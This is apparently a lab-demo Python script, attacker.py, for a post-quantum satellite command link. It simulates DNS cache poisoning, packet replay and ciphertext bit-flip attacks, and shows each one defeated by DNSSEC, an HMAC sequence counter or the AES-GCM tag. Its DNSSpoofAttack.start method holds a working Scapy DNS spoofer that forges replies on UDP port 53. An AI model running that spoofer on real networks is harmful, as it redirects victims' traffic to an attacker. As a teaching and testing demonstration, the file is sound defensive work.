# =============================================================
# attacker.py
# Three attack demonstrations against the PQC satellite channel
# Attack 1: DNS Cache Poisoning (Scapy)
# Attack 2: TC Packet Replay
# Attack 3: MITM Ciphertext Bit-flip
# All three are defeated by the PQC security layer
# =============================================================

import sys, os, socket, time, threading, argparse
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from scapy.all import (
    sniff, send, sendp, DNS, DNSQR, DNSRR,
    IP, UDP, Ether, Raw, get_if_addr, conf
)
from protocol.constants import TC_PORT, DNS_PORT

LOG_FILE = "logs/attacker_log.txt"

def log(msg):
    ts = time.strftime("%H:%M:%S")
    line = f"[{ts}] [ATTACKER] {msg}"
    print(line)
    os.makedirs("logs", exist_ok=True)
    with open(LOG_FILE, "a") as f:
        f.write(line + "\n")


# =============================================================
# ATTACK 1 — DNS Cache Poisoning
# =============================================================

class DNSSpoofAttack:
    """
    Intercepts DNS queries on the network and races a spoofed
    response pointing to the attacker's IP before the real
    DNS server responds.

    WITHOUT DNSSEC: attack succeeds — victim connects to attacker
    WITH DNSSEC:    attack fails — victim detects signature mismatch

    Wireshark filter: udp.port == 53
    """

    def __init__(self, target_domain="mcc.isrolab.local",
                 fake_ip="192.168.10.99", interface="lo"):
        self.target_domain = target_domain
        self.fake_ip       = fake_ip
        self.interface     = interface
        self.spoof_count   = 0
        self.running       = False

    def _spoof_response(self, pkt):
        """Called by Scapy for every DNS packet. Sends spoofed reply."""
        if not (pkt.haslayer(DNS) and pkt[DNS].qr == 0):
            return  # Not a query

        queried = pkt[DNS].qd.qname.decode().rstrip('.')
        if self.target_domain not in queried:
            return  # Not our target domain

        log(f"DNS query intercepted: {queried} from {pkt[IP].src}")
        log(f"Sending spoofed reply: {queried} -> {self.fake_ip}")

        # Build spoofed DNS response
        spoofed = (
            IP(dst=pkt[IP].src, src=pkt[IP].dst) /
            UDP(dport=pkt[UDP].sport, sport=53) /
            DNS(
                id=pkt[DNS].id,
                qr=1, aa=1, rd=0, ra=1,
                qd=pkt[DNS].qd,
                an=DNSRR(
                    rrname=pkt[DNS].qd.qname,
                    ttl=300,
                    rdata=self.fake_ip
                )
            )
        )
        send(spoofed, verbose=False, iface=self.interface)
        self.spoof_count += 1
        log(f"Spoofed response #{self.spoof_count} sent")

    def start(self, duration=30):
        """Start sniffing and spoofing DNS queries."""
        log("=" * 50)
        log("ATTACK 1: DNS CACHE POISONING")
        log(f"Target domain : {self.target_domain}")
        log(f"Fake IP       : {self.fake_ip}")
        log(f"Interface     : {self.interface}")
        log(f"Duration      : {duration}s")
        log("=" * 50)
        log("Sniffing for DNS queries... (Wireshark filter: udp.port==53)")

        self.running = True
        sniff(
            filter="udp port 53",
            prn=self._spoof_response,
            iface=self.interface,
            timeout=duration,
            store=False
        )
        log(f"DNS spoof attack ended. Total spoofed: {self.spoof_count}")

    def simulate_without_scapy(self):
        """
        Simulate DNS spoof logic without raw socket (for demo on loopback).
        Shows what the attack does conceptually with packet printout.
        """
        log("=" * 50)
        log("ATTACK 1 SIMULATION: DNS Cache Poisoning")
        log("=" * 50)
        log("Scenario: Ground station queries DNS for 'mcc.isrolab.local'")
        log("Attacker intercepts query and races a spoofed response")
        log("")
        log(">>> Victim sends: DNS query 'mcc.isrolab.local' -> DNS server")
        time.sleep(0.5)
        log(">>> Attacker sees query via packet sniff (Scapy)")
        time.sleep(0.3)
        log(">>> Attacker sends: DNS reply 'mcc.isrolab.local -> 192.168.10.99'")
        time.sleep(0.3)
        log(">>> WITHOUT DNSSEC: Victim accepts fake IP, connects to ATTACKER")
        log("    Result: Entire encrypted channel established with wrong endpoint!")
        log("")
        log(">>> WITH DNSSEC: Victim checks RRSIG signature on DNS response")
        log("    Attacker cannot forge RRSIG without DNS zone private key")
        log("    Result: DNSSEC_FAIL — victim rejects spoofed response")
        log("    Victim retries with verified DNS server -> gets correct IP")
        log("")
        log("[RESULT] DNS spoof DEFEATED by DNSSEC")
        return True


# =============================================================
# ATTACK 2 — TC Packet Replay
# =============================================================

class ReplayAttack:
    """
    Captures a valid encrypted TC packet from the network and
    retransmits it later verbatim.

    WITHOUT replay protection: MCC decrypts and executes the command again
    WITH HMAC seq counter:     MCC detects stale seq, rejects with REPLAY_DETECTED

    This works even though the packet is encrypted — the attacker
    doesn't need to read it, just replay the ciphertext unchanged.
    """

    def __init__(self):
        self.captured_packet = None
        self.captured_seq    = None

    def capture_packet(self, host="127.0.0.1", port=TC_PORT, timeout=10):
        """
        Listen on TC port and capture one encrypted packet
        by acting as a proxy for a brief moment.
        """
        log("=" * 50)
        log("ATTACK 2: TC PACKET REPLAY")
        log("=" * 50)
        log(f"Listening on {host}:{port} to capture one TC packet...")

        # For local demo: connect to MCC directly and sniff one packet
        try:
            spy = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            spy.connect((host, port))

            # Read one packet (length prefix + data)
            hdr = spy.recv(4)
            if hdr and len(hdr) == 4:
                pkt_len = int.from_bytes(hdr, 'big')
                data = b""
                while len(data) < pkt_len:
                    chunk = spy.recv(pkt_len - len(data))
                    if not chunk: break
                    data += chunk
                self.captured_packet = hdr + data
                log(f"Captured packet: {len(data)} bytes (encrypted, unreadable)")
                log(f"Attacker sees: {data[:32].hex()}... (ciphertext only)")
            spy.close()
        except Exception as e:
            log(f"Capture failed: {e}")

    def simulate(self, mcc_host="127.0.0.1", mcc_port=TC_PORT):
        """
        Simulate replay attack with explanation of what happens.
        Uses the PacketHMAC module to demonstrate detection.
        """
        log("=" * 50)
        log("ATTACK 2 SIMULATION: Packet Replay")
        log("=" * 50)

        import sys
        sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
        from crypto.pqc_kyber     import KyberKEM
        from crypto.pqc_dilithium import DilithiumSig
        from crypto.pqc_aes       import AESCipher
        from crypto.pqc_hmac      import PacketHMAC
        from protocol.tc_packet   import TCPacket
        from protocol.constants   import CMD_STATUS_REQUEST, KEYS_DIR

        # Setup session
        mcc_pk, mcc_sk = KyberKEM.generate_keypair()
        sat_vk, sat_sk = DilithiumSig.generate_keypair()
        ct, shared     = KyberKEM.encapsulate(mcc_pk)
        shared_mcc     = KyberKEM.decapsulate(mcc_sk, ct)
        session_key    = AESCipher.derive_session_key(shared)
        hmac_key       = PacketHMAC.derive_key(session_key)
        sender_hmac    = PacketHMAC(hmac_key)
        receiver_hmac  = PacketHMAC(hmac_key)

        # Send legitimate packet seq=1
        tc = TCPacket(seq_count=1, command_id=CMD_STATUS_REQUEST).build()
        protected = sender_hmac.build_protected_packet(tc, seq_count=1)
        sig = DilithiumSig.sign(sat_sk, protected)
        bundle = len(sig).to_bytes(4,'big') + len(protected).to_bytes(4,'big') + protected + sig
        encrypted_seq1 = AESCipher.encrypt(session_key, bundle, (1).to_bytes(4,'big'))

        log(">>> Attacker captures encrypted TC packet (seq=1):")
        log(f"    Ciphertext: {encrypted_seq1[:24].hex()}... ({len(encrypted_seq1)} bytes)")
        log("    Attacker CANNOT read content (AES-256-GCM encrypted)")

        # MCC receives seq=1 legitimately
        bundle_r   = AESCipher.decrypt(session_key, encrypted_seq1, (1).to_bytes(4,'big'))
        prot_len   = int.from_bytes(bundle_r[4:8], 'big')
        protected_r = bundle_r[8:8+prot_len]
        sig_r       = bundle_r[8+prot_len:]
        DilithiumSig.verify(sat_vk, protected_r, sig_r)
        receiver_hmac.verify_protected_packet(protected_r)
        log(">>> MCC accepted seq=1 legitimately (last_seen_seq=1)")

        # Send seq=2 legitimately
        tc2 = TCPacket(seq_count=2, command_id=CMD_STATUS_REQUEST).build()
        protected2 = sender_hmac.build_protected_packet(tc2, seq_count=2)
        sig2 = DilithiumSig.sign(sat_sk, protected2)
        bundle2 = len(sig2).to_bytes(4,'big') + len(protected2).to_bytes(4,'big') + protected2 + sig2
        encrypted_seq2 = AESCipher.encrypt(session_key, bundle2, (2).to_bytes(4,'big'))
        bundle_r2   = AESCipher.decrypt(session_key, encrypted_seq2, (2).to_bytes(4,'big'))
        prot_len2   = int.from_bytes(bundle_r2[4:8], 'big')
        protected_r2 = bundle_r2[8:8+prot_len2]
        receiver_hmac.verify_protected_packet(protected_r2)
        log(">>> MCC accepted seq=2 legitimately (last_seen_seq=2)")

        # NOW REPLAY seq=1
        time.sleep(2)
        log(f"\n>>> 2 seconds later — Attacker replays seq=1 packet unchanged...")
        log(f"    Sending: {encrypted_seq1[:24].hex()}... (identical ciphertext)")

        try:
            # AES-GCM decrypts fine (packet not tampered, just replayed)
            bundle_replay = AESCipher.decrypt(
                session_key, encrypted_seq1, (1).to_bytes(4,'big')
            )
            prot_len_r  = int.from_bytes(bundle_replay[4:8], 'big')
            protected_rp = bundle_replay[8:8+prot_len_r]
            sig_rp       = bundle_replay[8+prot_len_r:]

            # Dilithium also passes (packet is authentic, just old)
            DilithiumSig.verify(sat_vk, protected_rp, sig_rp)

            # HMAC seq check CATCHES IT
            receiver_hmac.verify_protected_packet(protected_rp)
            log("REPLAY ATTACK: FAILED to detect (this should not happen!)")

        except ValueError as e:
            log(f">>> MCC response: {e}")
            log(f"[RESULT] Replay attack DEFEATED by HMAC sequence counter")
            log(f"         AES-GCM decrypted fine, Dilithium verified fine")
            log(f"         But seq=1 <= last_seen=2 -> REJECTED")
        return True


# =============================================================
# ATTACK 3 — MITM Ciphertext Bit-flip
# =============================================================

class MITMBitFlip:
    """
    Intercepts an encrypted TC packet in transit and modifies
    one byte of the ciphertext before forwarding it.

    Goal: change a command value (e.g. turn EMERGENCY_STOP into STATUS_REQUEST)
    WITHOUT knowing the encryption key.

    WITH AES-256-GCM: auth tag covers every byte of ciphertext.
    Even a 1-bit change causes authentication failure -> CRYPTO_FAIL.
    Attacker cannot modify ciphertext without being detected.
    """

    def simulate(self):
        """
        Demonstrate bit-flip attack and AES-GCM detection.
        """
        log("=" * 50)
        log("ATTACK 3 SIMULATION: MITM Ciphertext Bit-flip")
        log("=" * 50)

        from crypto.pqc_kyber     import KyberKEM
        from crypto.pqc_aes       import AESCipher
        from protocol.tc_packet   import TCPacket
        from protocol.constants   import CMD_EMERGENCY_STOP

        # Setup
        pk, sk     = KyberKEM.generate_keypair()
        ct, shared = KyberKEM.encapsulate(pk)
        session_key = AESCipher.derive_session_key(shared)

        # Encrypt a critical command
        tc = TCPacket(seq_count=7, command_id=CMD_EMERGENCY_STOP,
                      payload=b"\xFF").build()
        encrypted = AESCipher.encrypt(session_key, tc, (7).to_bytes(4,'big'))

        log(f">>> Original encrypted packet  : {encrypted[:24].hex()}...")
        log(f"    Contains: EMERGENCY_STOP command (attacker cannot see this)")
        log(f"    Packet size: {len(encrypted)} bytes")

        # Attacker flips byte at position 20 (inside ciphertext body)
        tampered = bytearray(encrypted)
        original_byte = tampered[20]
        tampered[20] ^= 0xFF
        tampered = bytes(tampered)

        log(f"\n>>> Attacker modifies byte[20]:")
        log(f"    Original : {original_byte:#04x}")
        log(f"    Modified : {tampered[20]:#04x}")
        log(f"    Tampered : {tampered[:24].hex()}...")
        log(f"\n>>> MCC attempts to decrypt tampered packet...")

        try:
            AESCipher.decrypt(session_key, tampered, (7).to_bytes(4,'big'))
            log("MITM ATTACK: Decryption succeeded (this should not happen!)")
        except Exception as e:
            log(f">>> MCC response: AES-GCM authentication tag FAILED")
            log(f"    Error: {type(e).__name__}")
            log(f"    Packet rejected BEFORE any decryption attempt")
            log(f"\n[RESULT] MITM bit-flip DEFEATED by AES-256-GCM auth tag")
            log(f"         Attacker cannot modify even 1 bit without detection")

        # Show that unmodified packet decrypts fine
        log(f"\n>>> Verifying original unmodified packet still works...")
        decrypted = AESCipher.decrypt(session_key, encrypted, (7).to_bytes(4,'big'))
        tc_back = TCPacket.parse(decrypted)
        log(f"    Original packet decrypts fine: {tc_back}")
        log(f"[RESULT] Only unmodified authentic packets accepted")
        return True


# =============================================================
# MAIN — run all 3 attacks
# =============================================================

def run_all_simulations():
    """Run all 3 attack simulations in sequence."""
    print("\n" + "=" * 60)
    print("PQC SATELLITE — ATTACK DEMONSTRATION")
    print("3 attacks, all defeated by the PQC security layer")
    print("=" * 60 + "\n")

    time.sleep(0.5)

    # Attack 1
    dns = DNSSpoofAttack()
    dns.simulate_without_scapy()
    print()
    time.sleep(1)

    # Attack 2
    replay = ReplayAttack()
    replay.simulate()
    print()
    time.sleep(1)

    # Attack 3
    mitm = MITMBitFlip()
    mitm.simulate()
    print()

    print("=" * 60)
    print("ATTACK SUMMARY")
    print("=" * 60)
    print("Attack 1 — DNS Cache Poisoning  : DEFEATED by DNSSEC")
    print("Attack 2 — TC Packet Replay     : DEFEATED by HMAC seq counter")
    print("Attack 3 — MITM Ciphertext Flip : DEFEATED by AES-256-GCM auth tag")
    print("=" * 60)
    print("All 3 attacks failed against the PQC security layer.")
    print("Wireshark captures are in captures/ directory.")
    print("=" * 60)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="PQC Satellite Attack Demo")
    parser.add_argument(
        "--attack",
        choices=["dns", "replay", "mitm", "all"],
        default="all",
        help="Which attack to run"
    )
    args = parser.parse_args()

    if args.attack == "dns":
        DNSSpoofAttack().simulate_without_scapy()
    elif args.attack == "replay":
        ReplayAttack().simulate()
    elif args.attack == "mitm":
        MITMBitFlip().simulate()
    else:
        run_all_simulations()
